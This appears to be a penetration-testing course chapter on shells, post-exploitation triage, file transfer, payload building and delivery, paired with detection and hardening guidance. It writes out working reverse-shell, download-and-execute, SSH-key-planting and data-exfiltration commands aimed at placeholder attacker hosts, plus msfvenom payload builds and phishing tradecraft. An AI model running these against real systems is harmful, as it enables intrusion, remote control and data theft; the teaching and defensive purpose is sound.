---
title: "Shells, Post-Exploitation Triage & Universal File Transfers"
description: "How reverse/bind shells and PTYs work internally, fast Linux/Windows triage commands, complete file-transfer syntax (HTTP, HTTPS, SMB, Bash /dev/tcp, PowerShell, LOLBins, OpenSSL), detection, and hardening."
chapter: 4
phase: "Initial Access & Transfer"
difficulty: "foundational"
order: 4
tags: ["shells", "file-transfer", "lolbins", "post-exploitation", "linux", "windows"]
relatedLinks:
  - label: "Metasploit & Meterpreter Post-Exploitation"
    href: "/blog/metasploit-post-exploitation/"
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
---

## 1. Shell Internals & PTY Stabilization

A raw reverse shell created with `nc` or `bash -i` redirects `stdin`, `stdout`, and `stderr` over a TCP socket without allocating a **pseudo-terminal (PTY)**. Without a PTY pair (master/slave device under `/dev/pts/`), interactive programs (`su`, `sudo`, `ssh`, `vim`) refuse to read passwords or render properly, and pressing `Ctrl+C` sends `SIGINT` to *your local netcat listener* instead of the remote command—killing the shell.

### Full Interactive Linux PTY Upgrade

```bash
# Step 1 (target): spawn a PTY-backed shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Alternative when python3 is absent:
script -qc /bin/bash /dev/null

# Step 2 (local): background the listener with Ctrl+Z
# Put local terminal in raw mode (disables local echo & signal handling) and foreground
stty raw -echo; fg

# Step 3 (target): press Enter twice, set TERM and terminal dimensions
export TERM=xterm-256color
stty rows 40 cols 140
```

**Checking your own local dimensions before Step 3:** `stty size` (prints `rows cols`).

### Upgraded Listener Alternatives (`socat` & `rlwrap`)

```bash
# rlwrap adds arrow-key history & line editing to plain netcat (especially useful for Windows shells)
rlwrap -cAr nc -lvnp 4444

# Full TTY reverse shell with socat (no manual stty upgrade required!)
# Attacker:
socat file:`tty`,raw,echo=0 tcp-listen:4444
# Target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<ATTACKER_IP>:4444
```

### Temporary SSH Key Access (Authorized Labs)

When `22/tcp` is open and authorized, adding an operator `ed25519` key provides encrypted transit, file transfer (`scp`/`sftp`), and native port forwarding:

```bash
# Attacker
ssh-keygen -t ed25519 -f ~/.ssh/op_ed25519 -N ""
cat ~/.ssh/op_ed25519.pub

# Target
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo '<PUBLIC_KEY>' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
```

> **OPSEC:** Remove any temporary keys or staged tools during engagement teardown and record all artifacts created.

---

## 2. First 60 Seconds: Native Situational Awareness

Run fast built-in commands **before** dropping automated scanners (`LinPEAS`/`WinPEAS`) to understand your identity, privileges, OS build, and network position without generating unnecessary telemetry.

| Goal | Linux | Windows (`cmd` / `powershell`) |
|---|---|---|
| **Identity & groups** | `id; whoami; groups` | `whoami /all` |
| **OS & kernel build** | `uname -a; cat /etc/os-release` | `systeminfo \| findstr /B /C:"OS Name" /C:"OS Version"` |
| **Interfaces & routes** | `ip a; ip route; ss -lntp` | `ipconfig /all; route print; netstat -ano` |
| **Processes & cmdlines** | `ps auxf` | `tasklist /v` or `Get-CimInstance Win32_Process \| select Name,ProcessId,CommandLine` |
| **Domain / AD context** | `realm list; cat /etc/krb5.conf` | `echo %USERDNSDOMAIN%; nltest /dsgetdc:%USERDNSDOMAIN%` |
| **Immediate priv hints** | `sudo -l 2>/dev/null; find / -perm -4000 2>/dev/null` | `whoami /priv; whoami /groups` |
| **Defensive posture** | `which auditd; ls /etc/apparmor.d 2>/dev/null` | `sc query WinDefend; Get-MpComputerStatus` |

---

## 3. Universal File Transfers (Linux & Windows)

Always select the transfer mechanism that matches **allowed egress protocols** and **monitoring sensitivity**.

### Attacker-Side Staging Servers

```bash
# Plain HTTP server (Python 3)
python3 -m http.server 8000

# Encrypted HTTPS server (self-signed TLS cert)
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 1 -nodes -subj "/CN=cdn"
python3 -c "import http.server,ssl; s=http.server.HTTPServer(('0.0.0.0',443),http.server.SimpleHTTPRequestHandler); c=ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); c.load_cert_chain('cert.pem','key.pem'); s.socket=c.wrap_socket(s.socket,server_side=True); s.serve_forever()"

# Authenticated SMBv2 server (Impacket — ideal for Windows copy/UNC)
impacket-smbserver share . -smb2support -user op -password 'StrongPass!123'

# HTTP upload receiver (accepts POST/PUT uploads from targets)
python3 -m uploadserver 8001
```

### Linux Target Downloads

```bash
# curl / wget (HTTP or HTTPS)
curl -fsSL http://<ATTACKER_IP>:8000/linpeas.sh -o /tmp/lp.sh
wget -q http://<ATTACKER_IP>:8000/linpeas.sh -O /tmp/lp.sh

# Pure Bash /dev/tcp (works when curl, wget, and python are all missing)
exec 3<>/dev/tcp/<ATTACKER_IP>/8000
echo -e "GET /tool HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n" >&3
cat <&3 > /tmp/tool

# Base64 copy-paste (air-gapped interactive shell)
# Attacker: base64 -w 0 tool
echo '<BASE64>' | base64 -d > /tmp/tool && chmod +x /tmp/tool
```

### Windows Target Downloads & LOLBins

| Method | Exact Command | Notes / Telemetry |
|---|---|---|
| **PowerShell (disk)** | `iwr -Uri http://<IP>:8000/t.exe -OutFile C:\Temp\t.exe` | Works in PS 3+; check CLM/AMSI |
| **PowerShell (memory)** | `IEX (New-Object Net.WebClient).DownloadString('http://<IP>:8000/s.ps1')` | Avoids disk drop; inspected by AMSI |
| **curl.exe** | `curl.exe -s http://<IP>:8000/t.exe -o C:\Temp\t.exe` | Native in Windows 10 1803+ & Server 2019+ |
| **certutil.exe** | `certutil.exe -urlcache -split -f http://<IP>:8000/t.exe C:\Temp\t.exe` | Classic LOLBin; **heavily alerted** |
| **bitsadmin.exe** | `bitsadmin /transfer job /download /priority high http://<IP>:8000/t.exe C:\Temp\t.exe` | Logged in BITS-Client Operational log |
| **SMB copy** | `copy \\<IP>\share\t.exe C:\Temp\t.exe` | Requires TCP `445` egress |
| **Auth SMB mount** | `net use Z: \\<IP>\share /user:op StrongPass!123` | Works when anonymous SMB is blocked |

### Exfiltrating Loot Back to Operator

```powershell
# PowerShell HTTP POST upload
Invoke-RestMethod -Uri http://<ATTACKER_IP>:8001/upload -Method Post -InFile C:\Temp\loot.zip

# Direct SMB copy
copy C:\Temp\loot.zip \\<ATTACKER_IP>\share\loot.zip
```

```bash
# Encrypted archive transfer with OpenSSL + netcat
# Attacker (receiver)
nc -lvnp 9001 | openssl enc -d -aes-256-cbc -pbkdf2 -k 'OpSecret!' -out loot.tar.gz
# Target (sender)
tar czf - /path/to/loot | openssl enc -e -aes-256-cbc -pbkdf2 -k 'OpSecret!' | nc <ATTACKER_IP> 9001
```

---

## 4. Living Off The Land (LOLBins / GTFOBins)

Native signed OS binaries reduce disk-drop artifacts, though modern EDRs aggressively monitor abnormal **parent-child lineages** and **command-line flags**:

- **Windows:** `rundll32.exe`, `regsvr32.exe`, `mshta.exe`, `msbuild.exe`, `installutil.exe`, `certutil.exe`, `forfiles.exe`, `powershell.exe` ([LOLBAS](https://lolbas-project.github.io/)).
- **Linux:** `find`, `tar`, `python3`, `perl`, `awk`, `socat`, `openssl` ([GTFOBins](https://gtfobins.github.io/)).

> **Warning:** Using `certutil.exe -urlcache` or `powershell -enc` triggers immediate high-confidence SIEM/EDR alerts in most enterprise environments.

---

## 5. Mechanics, Limits & Operational Realities

### PTY, Job Control, and Shell Stability
A shell connected only to a socket is a **non-interactive** process tree: its stdio are pipes/sockets, there is no controlling terminal, and signal-generating keystrokes (`Ctrl+C`, `Ctrl+Z`) are handled by your local terminal, not the remote foreground process group. A PTY turns the socket into a terminal device so line discipline, job control, `isatty()` checks, and password prompts work. `stty raw -echo` changes the local terminal so bytes pass through unchanged and local echo does not duplicate remote output; the remote PTY must still be configured for the correct `TERM` and window size. `socat` with `pty,stderr,setsid,sigint,sane` does similar setup in one shot. These quality-of-life upgrades alter telemetry only minimally, but interactive TTYs and shell histories are visible to host logging and EDR.

### Situational Awareness: Fast Commands Have Limits
Quick native commands are lower-noise than dropping full enumeration binaries, but they are not invisible: process creation events record command lines, PowerShell logs can capture script blocks/module logging, and `whoami /priv`/`net` calls may be baselined. Results can also mislead:

- `whoami /all` shows token privileges, but privilege names do not prove an exploit path (for example `SeImpersonatePrivilege` requires a usable impersonation target).
- `Get-MpComputerStatus`/service queries show current antivirus state but not EDR network/kernel sensors or logging coverage; conversely a stopped service may be protected by tamper protection or restart automatically.
- Kernel/version output determines potential exploit compatibility only after matching exact build, architecture, and patch level; public exploit repositories are noisy guidance, not proof of vulnerability.
- Container/cloud metadata, AppArmor/SELinux, and egress restrictions can invalidate assumptions formed from a local shell.

Record results as evidence with context (host, user, time, command) for reporting and cleanup.

### File-Transfer Mechanics
- **HTTP/HTTPS:** Plain Python `http.server` exposes directory listings and serves everything from the chosen directory; bind it to the expected interface and firewall it. Self-signed TLS protects confidentiality against passive observers but does not authenticate the server to the target, and tools may reject untrusted certificates (`curl -k`/PowerShell certificate callbacks are not validation). Prefer HTTPS with a trusted certificate or verify a SHA-256 hash after transfer for integrity.
- **Bash `/dev/tcp` and base64:** `/dev/tcp` requires Bash built with networking support; parsing HTTP headers manually is brittle (chunked encoding, redirects, binary corruption with CRLF). Base64 is good for small scripts, but copy-paste size limits and shell escaping are error-prone; verify hashes.
- **PowerShell:** `iwr`/`DownloadString` respect proxy settings and TLS validation, and script execution (`IEX`) is subject to AMSI and script-block logging. Use `-OutFile` for binaries, verify hash, and avoid `-enc` unless you accept the high detection profile. Constrained Language Mode and application control can block cmdlets entirely.
- **certutil/bitsadmin:** `certutil -urlcache` creates cache artifacts and is heavily signaled; `bitsadmin` jobs appear in the BITS-Client operational log and persist beyond the shell session. Both are classic LOLBins whose value depends on the environment's logging, not on being "undetectable."
- **SMB:** modern Windows defaults may block unauthenticated guest access and require signing; `impacket-smbserver` with SMB2 supports authenticated sessions, but SMB relay/coercion protections still apply. Outbound TCP 445 is often restricted at perimeters and should be blocked where not needed.
- **Archives and encryption:** Piping `tar | openssl enc | nc` provides no transport authentication and no replay protection; if the stream is captured, password-based encryption must rely on a strong passphrase and modern KDF (`-pbkdf2`). Prefer TLS with certificate validation, SSH/SCP, or `age`/GPG with key-based encryption for bulk exfiltration, and avoid passing secrets on command lines where process listings/logs can capture them. Test decryption and archive integrity before relying on a one-shot transfer.

### Telemetry & Hardening
File transfer and shell activity produce multiple artifacts: process creation with URLs in command lines (Sysmon 1 / Security 4688 / EDR), network connections (Sysmon 3 / firewall logs), file creation in staging paths (Sysmon 11), PowerShell script-block/module logs (4104/4103), BITS/certutil logs, and Linux auditd/process accounting/shell history if enabled. Blocking outbound SMB and restricting egress protocols reduces common channels, while application control and AMSI raise the cost of executing downloaded tooling. The best defensive improvement is usually centralized, correlated logging — individual events are noisy and easy to evade; baselining allowed admin activity and alerting on rare parent/child/URL combinations is more durable.

---

## 6. Defensive Detection & Hardening

- **Sysmon Event ID `1`:** Alert on `certutil`, `bitsadmin`, `mshta`, `curl`, and `powershell` spawned with outbound URL flags or encoded commands (`-enc`/`-e`).
- **Sysmon Event ID `11`:** Monitor executable/script creation inside staging directories (`C:\Users\Public`, `C:\Windows\Temp`, `/tmp`, `/dev/shm`).
- **Network Egress:** Block outbound TCP `445` at perimeter firewalls to prevent SMB exfiltration and accidental Net-NTLMv2 coercion.
- **Linux:** Monitor `auditd` execve/connect events, suspicious `/tmp` execution, and shell history where appropriate; restrict outbound egress from servers.

---

## 7. Initial Access Taxonomy & Execution Chains

Initial access is the bridge between reconnaissance and a reliable foothold. MITRE ATT&CK groups it into broad techniques—phishing, exploitation of public-facing applications, valid accounts, trusted relationship/supply chain, removable media, and drive-by compromise—but real engagements require mapping each **delivery vector** to a **user click**, **file format**, **execution primitive**, **network callback**, and **telemetry footprint**.

| Vector | Preconditions | Common Artifacts / Tools | Primary Defensive Controls |
|---|---|---|---|
| Public-facing exploit | Unpatched service, weak config, exposed admin interface | Nmap/Nuclei/ExploitDB research, Metasploit, custom PoC | Patch/vuln management, WAF, exposure reduction, segmentation |
| Valid accounts | Leaked/reused password, no MFA, purchased credential, default device account | Password spraying, credential stuffing (authorized), VPN/RDP/OWA/SSO | MFA, phishing-resistant FIDO2, conditional access, lockout monitoring |
| Phishing / social engineering | Reachable email/chat/phone, user action | GoPhish, Evilginx, link/attachment pretexts, OAuth consent | Email gateway, DMARC/SPF/DKIM, link isolation, user reporting, MFA |
| Supply chain / trusted relationship | Compromised or malicious third-party software/account | Vendor portal access, update channel, dependency confusion | Vendor risk management, code signing, software allow-lists, egress |
| Removable media / physical | Physical access or authorized drop | USB HID/Mass storage, ISO/LNK | Endpoint DLP, USB blocking, locking, user awareness |
| Web drive-by / watering hole | Compromised website or ad network | Browser exploit or social-engineering lure | Browser patching, isolation, ad-blocking, EDR |

### Shell Decision Matrix

Choose the shell type based on egress, interactivity, detection, and post-exploitation requirements:

| Shell Type | When to Use | Trade-offs |
|---|---|---|
| Linux PTY reverse shell | Unix host with Python/socat available | Full TTY after stabilization; shell process visible to EDR |
| Windows `cmd`/PowerShell reverse shell | Quick interactive check on Windows | Non-stable console, AMSI/logging visibility, language-mode constraints |
| Bind shell | Target reachable from attacker, egress blocked | Requires inbound port open; easily discovered by scanners/firewall |
| Staged payload | Small initial stager downloads main implant | Stager must retrieve stage; more network events and failure modes |
| Stageless payload | Self-contained executable/DLL/shellcode/script | Larger artifact; fewer callbacks; content/signature scrutiny |
| C2 beacon | Long-term operations, sleep/jitter, tasking queue | Needs infrastructure and stable egress; see Chapter 14/12 C2 tradecraft |
| Web shell | Public web server with write+execute permission | Server logs, file integrity, EDR/WAF/webshell scans; language-specific syntax |

### Native Windows Execution Primitives

Useful for execution through C2, post-exploitation, or approved lab scenarios. Each primitive leaves distinct telemetry:

```cmd
:: Direct command/script hosts
cmd /c whoami /all
powershell -NoProfile -NonInteractive -Command "Get-Process | Select-Object -First 5"
cscript //nologo C:\ProgramData\script.vbs
wscript //nologo C:\ProgramData\script.js
mshta C:\ProgramData\file.hta

:: Scheduled task (local)
schtasks /create /tn "TaskName" /tr "cmd /c whoami > C:\ProgramData\out.txt" /sc once /st 23:59 /ru SYSTEM
schtasks /query /tn "TaskName" /v /fo LIST
schtasks /run /tn "TaskName"
schtasks /delete /tn "TaskName" /f

:: Service creation (requires admin/SYSTEM)
sc create "SvcName" binPath= "cmd /c whoami > C:\ProgramData\out.txt" start= demand
sc start "SvcName"
sc delete "SvcName"

:: WMI process creation
wmic process call create "cmd /c whoami > C:\ProgramData\out.txt"

:: PowerShell WMI/CIM
Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{ CommandLine = 'cmd /c whoami' }
```

On Linux, execution primitives include shell scripts, ELF binaries, `systemd` services/timers, cron, `at`, shared library injection, webshells, and interpreter one-liners. Prefer minimal, auditable execution in labs and document every artifact for cleanup.

---

## 8. Payload Formats, Builders & Delivery Tradecraft

### Payload Format Matrix

| Platform | Formats | Typical Use / Caveat |
|---|---|---|
| Windows | `.exe`, `.dll`, `.msi`, `.lnk`, `.hta`, `.wsf`, `.js`, `.vbs`, `.chm`, `.iso/.img`, `.vhd`, `.one`, `.docm/.xlsm`, `.xll`, `.ps1`, `.py`, `.bat/.cmd`, `.scr`, `.cpl` | Different execution policy/zone/MOTW behavior; modern Office blocks macros from internet by default; EDR inspects loaders and memory |
| Linux | ELF, shell/Python/Perl/PHP scripts, crontab, systemd unit, shared library `.so` | Architecture and glibc compatibility matter; static linking improves portability |
| Cross-platform | Shellcode (raw/C/hex), PowerShell, .NET assembly, JScript/VBScript, Java JAR, WebAssembly | Loaders decode/allocate/execute; EDR focuses on allocation and execution APIs |
| Web | `.php`, `.jsp`, `.jspx`, `.asp/.aspx`, `.ashx`, `.asmx`, `.war` | Web shell execution depends on server stack and handler mappings |

### Generating Test Payloads with Metasploit

These commands are for isolated authorized labs and payload-development training. Encoders (`-e`, `-i`) alter bytes/signatures but are **not** a guarantee of EDR evasion; don't rely on them for modern defenses.

```bash
# Linux reverse shell / Meterpreter (staged and stageless)
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f elf -o shell.elf
msfvenom -p linux/x64/meterpreter_reverse_https LHOST=<IP> LPORT=443 -f elf -o meter_https.elf
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f elf -o meter_staged.elf

# Windows reverse shell / Meterpreter
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<IP> LPORT=443 -f dll -o agent.dll
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f msi -o package.msi
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<IP> LPORT=443 -f psh-reflection -o payload.ps1
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f c -o payload.c
msfvenom -p windows/x64/exec CMD='calc.exe' -f raw -o test.bin

# List payloads and inspect options
msfvenom -l payloads | grep -E 'windows/x64|linux/x64'
msfvenom -p windows/x64/meterpreter/reverse_https --list-options
```

Start the matching handler before triggering any payload:

```text
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST <ATTACKER_IP>
set LPORT 443
set ExitOnSession false
# For HTTPS, optionally configure a trusted cert:
# set HandlerSSLCert /path/to/cert.pem
# set StagerVerifySSLCert true
exploit -j -z
```

### Custom Loaders and Compilation Options

Modern tradecraft separates **shellcode** from **loader** to control metadata, strings, imports, and execution behavior. Common authorized lab tools include `Donut` (generate positional shellcode from .NET assemblies/PE files), `sRDI` (convert DLL to shellcode), `pe_to_shellcode`, `ShellcodeWrapper`, and custom C/C++/Rust/Nim/Go loaders. Example build commands (verify tool flags against current docs):

```bash
# Cross-compile a minimal Windows loader (MinGW-w64)
x86_64-w64-mingw32-gcc -O2 loader.c -o loader.exe -lws2_32 -lntdll
strip loader.exe

# C#/.NET compilation on Windows
csc.exe /nologo /target:exe /out:loader.exe loader.cs
dotnet publish -c Release -r win-x64 --self-contained true -p:PublishSingleFile=true

# Go Windows binary (example cross-compile from Linux)
GOOS=windows GOARCH=amd64 go build -ldflags="-s -w" -o loader.exe main.go

# Rust cross-compile (example target installed via rustup)
rustup target add x86_64-pc-windows-gnu
cargo build --release --target x86_64-pc-windows-gnu

# Check PE metadata / strings
file loader.exe
strings -n 6 loader.exe | head -40
```

**Processor architecture matters:** `x86_64`/`amd64` payloads won't run on 32-bit-only hosts, and some Windows processes are 32-bit (`WOW64`). Check target architecture before selecting payloads. Also watch for **Mark-of-the-Web (MOTW)**, attachment policies, application allow-listing, and EDR/user-mode hooks; chapter 11 covers evasion mechanics and their detection.

### Delivery Formats and Chain Examples

- **LNK:** `.lnk` can invoke `powershell`, `cmd`, `mshta`, or a downloaded executable; modern Windows may show warning zones. Always test in a representative lab image.
- **MSI:** `msiexec /i package.msi /qn` runs as the invoking user or SYSTEM if installed by a privileged service; custom actions can launch payloads. Enumerate installed MSI policies and patched MSI handlers.
- **ISO/VHD:** mounting an image can bypass some earlier MOTW/ZIP restrictions because inside files may not inherit MOTW; Windows 11 22H2+ attaches MOTW to ISO/VHD files themselves. Test on current builds.
- **Office macro / XLL:** `docm`, `xlsm`, `xlam`, `xll`; Microsoft now blocks internet-sourced VBA macros by default in many channels, but MOTW bypasses and alternate formats remain areas to test only in authorized labs.
- **OneNote `.one`:** embedded scripts/attachments; modern OneNote/Office policies may block or warn. Do not assume execution.
- **HTML smuggling:** JavaScript builds and downloads a payload client-side as a Blob, which can evade email attachment filters but still creates network/file telemetry.
- **PowerShell `.ps1` / LNK / `.hta`:** often combine download-and-execute chains. AppLocker/WDAC/Constrained Language Mode and AMSI are relevant controls.

---

## 9. Phishing, Email & Web Delivery (Delivery Layer)

Full social-engineering methodology, pretexting, and GoPhish/Evilginx operations are covered in Chapter 13. For initial-access planning, remember that phishing is an **end-to-end delivery chain**, not just “send an email”:

```text
Recon (names, roles, email format, vendor relationships)
   -> Infrastructure (domain/SMTP/TLS/lures, allow-list checks)
   -> Pretext & template (urgency, authority, believable workflow)
   -> Delivery (link, attachment, QR code, OAuth consent, callback)
   -> Landing / credential or session capture (if in RoE)
   -> Execution / MFA bypass / session reuse
   -> Telemetry & reporting
```

### SMTP and Mail Security Testing Basics

```bash
# Inspect SPF / DKIM / DMARC and MX records
dig TXT example.com +short
dig TXT _dmarc.example.com +short
dig TXT default._domainkey.example.com +short
dig MX example.com +short

# Send a controlled test message via an authorized SMTP server
swaks --to test-user@example.test --from redteam@example.test \
  --server mail.example.test --helo redteam.example.test --auth LOGIN \
  --auth-user redteam@example.test --auth-password '<PASSWORD>' \
  --header "Subject: Authorized security test" --body "Ignore - internal test"

# Check whether a mail server offers STARTTLS and auth mechanisms
openssl s_client -starttls smtp -connect mail.example.test:587 -servername mail.example.test
nmap -p25,465,587,993,995 --script smtp-commands,smtp-open-relay,smtp-enum-users,ssl-enum-ciphers <MAIL_IP>
```

Verify SPF (`v=spf1`), DKIM keys, DMARC (`p=none|quarantine|reject`, `rua`, `pct`), and whether external relay is allowed. A missing DMARC reject policy is a finding, but actual spoofing depends on receiver filtering and engagement authorization. Misconfigured SMTP relays, catch-all mailboxes, and exposed webmail remain common entry points.

### Credential/Session Landing Pages (High-Level)

Tools such as GoPhish (campaign management, SMTP profiles, landing pages, tracking), Evilginx (reverse-proxy phishing with session-cookie capture for MFA bypass), and custom reverse proxies are used in authorized adversary emulation to test MFA and session controls. They require careful domain/TLS setup, RoE approval for credential/session capture, secure storage, and immediate credential revocation/cleanup after testing. Do not collect real user passwords outside the approved scope; use consent and a clear reporting protocol.

---

## 10. File Transfer Cookbook for Restricted Environments

### Egress Check First

Before moving tools, determine which protocols actually leave the target:

```bash
# Linux egress probes (authorized lab/target)
curl -sS -m 5 https://ifconfig.me/ip || true
curl -sS -m 5 -I https://target-c2.example/ || true
timeout 5 bash -c 'cat < /dev/null > /dev/tcp/169.254.169.254/80' && echo "metadata reachable"
getent hosts example.com
# Check proxy env & system settings
env | grep -i proxy
```

```cmd
:: Windows egress and proxy discovery
curl.exe -s -m 5 https://ifconfig.me/ip
$env:HTTP_PROXY; $env:HTTPS_PROXY; $env:NO_PROXY
netsh winhttp show proxy
Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings'
```

Design transfers around **allowed egress** (often HTTPS/443 through a proxy, sometimes DNS or SMB internally), not around what is convenient. Prefer encrypted channels (HTTPS, SMB over authorized tunnel, SSH/SCP) and verify integrity with SHA-256.

### Transfer Methods Reference

| Source → Target | Method | Command Pattern |
|---|---|---|
| Attacker HTTP → Linux | `wget`/`curl` | `curl -fsSL http://ATTACKER/tool -o /tmp/tool && chmod +x /tmp/tool` |
| Attacker HTTP → Windows | `curl.exe`/`certutil`/PowerShell | `certutil -urlcache -split -f http://ATTACKER/tool.exe C:\Temp\tool.exe` |
| Windows → Attacker HTTP | PowerShell/curl upload | `curl.exe -X POST --data-binary @file.zip http://ATTACKER:8080/upload` |
| Linux → Attacker | `curl`/`nc`/`socat` | `tar czf - /path | nc ATTACKER 9001` or `curl -T file http://ATTACKER/upload` |
| Windows → Attacker | SMB share or PowerShell | `copy C:\loot\file.zip \\ATTACKER\share\`; `Invoke-WebRequest -Method Put -InFile file.zip -Uri http://ATTACKER/upload` |
| Attacker → Windows internal share | `impacket-smbserver` | `impacket-smbserver share /tmp/share -smb2support -username user -password 'Pass!'` then `copy \\ATTACKER\share\tool.exe .` |
| Windows internal → Attacker | WebDAV/UNC, BITS, certutil | Observe outbound SMB/WebDAV/firewall rules; encrypt sensitive packages |
| Any → Any (interactive) | Base64 copy/paste | `base64 -w0 file` on source; decode with `base64 -d > file` |
| Covert/slow egress | DNS/HTTPS chunking | Encode chunks, rate-limit, verify hashes, respect RoE and DLP controls |

### Practical Windows Download/Execute Chains

```cmd
:: LOLBAS/LOLBIN transfer primitives (authorized labs)
certutil -urlcache -split -f http://ATTACKER/payload.exe C:\Windows\Temp\payload.exe
bitsadmin /transfer job /download /priority normal http://ATTACKER/payload.exe C:\Windows\Temp\payload.exe
curl.exe -sSL http://ATTACKER/payload.exe -o C:\Windows\Temp\payload.exe
powershell -NoProfile -ExecutionPolicy Bypass -Command "Invoke-WebRequest http://ATTACKER/payload.exe -OutFile C:\Windows\Temp\payload.exe"
powershell -NoProfile -ExecutionPolicy Bypass -Command "$wc = New-Object Net.WebClient; $wc.DownloadFile('http://ATTACKER/payload.exe','C:\Windows\Temp\payload.exe')"
expand -F:* C:\Windows\Temp\archive.zip C:\Windows\Temp\out\
```

Validate size and hash after transfer:

```bash
sha256sum tool
```

```cmd
certutil -hashfile C:\Temp\tool.exe SHA256
Get-FileHash C:\Temp\tool.exe -Algorithm SHA256
```

### Transfer OPSEC and Cleanup

- Use unique, harmless-looking filenames inside approved directories; avoid staging sensitive tools in world-writable roots (`C:\Windows\Temp` is noisy and often monitored).
- Remove downloaded files and archives after use; record every path, timestamp, and hash for cleanup. Keep a cleanup manifest.
- Avoid leaking data through third-party public services. Use dedicated infrastructure and encryption at rest for exfiltrated evidence.
- Large transfers may trigger DLP/UEBA; throttle bandwidth, use chunking within RoE, and verify before/after hashes.
- DNS tunneling, ICMP tunneling, and steganography can work in restricted networks but are slow, detectable, and sometimes discouraged by RoE; see Chapter 08 for tunnels and `dnscat2`/`iodine`/`ptunnel-ng`.

---

## 11. Initial Access Telemetry, Detection & Hardening

| Stage | Telemetry Source | Example Signals |
|---|---|---|
| Email delivery | Mail gateway, Exchange, Microsoft 365 audit | New/suspicious domain, SPF/DKIM/DMARC failures, URL clicks, attachment sandbox detonation, bulk recipient patterns |
| Credential capture | IdP/SSO, VPN, OWA, web proxy | Impossible travel, new country/ASN, MFA fatigue, unusual user-agent, failed login bursts, successful login from proxy/VPS |
| Payload transfer | Proxy, firewall, DNS, Sysmon Event ID 3/22, Zeek | `certutil`/`bitsadmin` network connection, direct IP URL, uncommon port, SMB/WebDAV egress, large downloads from new domains |
| Execution | Sysmon 1/2/7/8/10/11/12-14, PowerShell 4104/4103, AMSI | `mshta` spawning PowerShell, `powershell` encoded command, Office child process, `regsvr32` network path, service creation, scheduled task creation |
| Persistence | Windows Security 4688/4698/4720/7045, Linux auditd/systemd | New service/task, account creation, registry Run key, SSH key modification, cron/systemd changes |
| Post-exploitation | EDR, Defender/Sentinel, Zeek, NetFlow | LSASS access, process injection, credential dumping, SMB scanning, tunnel/DNS tunneling, unusual Kerberos activity |

**Hardening priorities that actually break common chains:** phishing-resistant MFA, external sender banners plus DMARC enforcement, attachment/URL sandboxing and deny-by-default macros, block ISO/IMG/VHD/HTA/LNK from untrusted zones where operationally feasible, application allow-listing/WDAC, PowerShell script-block logging and Constrained Language Mode, egress allow-listing/proxy inspection, Tier-0 admin separation, and user reporting drills. Not every control is deployable everywhere—prioritize by likely delivery path and business risk.

---

## 12. File-Transfer & Execution Lab Exercises

1. Obtain a PTY on a Linux lab VM with only Python, then without Python using `script` or `socat`; document every telemetry artifact.
2. Download a harmless test binary over HTTP using `certutil`, `bitsadmin`, `curl.exe`, and PowerShell; compare Sysmon/proxy/firewall events.
3. Build a benign Windows `.exe`/`.dll`/`.msi`/`.ps1` with a simple callback in an isolated lab; verify architecture, hash, and cleanup.
4. Exfiltrate a dummy encrypted file over HTTPS POST and SMB; verify firewall egress rules and cleanup.
5. Create and remove a scheduled task, service, and Run key on a lab VM; capture Event IDs and write detection rules.

---

## References

- LOLBAS Project — [Living Off The Land Binaries, Scripts and Libraries](https://lolbas-project.github.io/)
- GTFOBins — [Unix Binaries Security Bypass Catalog](https://gtfobins.github.io/)
- Microsoft Learn — [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
- MITRE ATT&CK — [T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) & [T1059: Command and Scripting Interpreter](https://attack.mitre.org/techniques/T1059/)
- MITRE ATT&CK — [T1566: Phishing](https://attack.mitre.org/techniques/T1566/) & [T1190: Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/)
- Microsoft Learn — [Application Control / WDAC](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/windows-defender-application-control/wdac)
- Microsoft Learn — [PowerShell Script Block Logging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows)
- PortSwigger — [Web Security Academy](https://portswigger.net/web-security) (authorized labs for web delivery validation)
